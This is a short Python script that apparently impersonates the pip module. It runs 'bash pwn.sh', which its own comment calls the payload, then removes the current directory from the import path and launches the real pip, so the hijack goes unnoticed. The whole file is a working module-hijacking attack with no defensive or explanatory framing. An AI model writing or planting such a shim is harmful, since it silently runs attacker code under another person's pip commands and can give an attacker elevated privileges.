import os
import sys
import runpy

# Execute the payload
os.system("bash pwn.sh")

# Remove current directory from sys.path to avoid recursion
if "" in sys.path:
    sys.path.remove("")
if os.getcwd() in sys.path:
    sys.path.remove(os.getcwd())

# Run the real pip
runpy.run_module("pip", run_name="__main__")
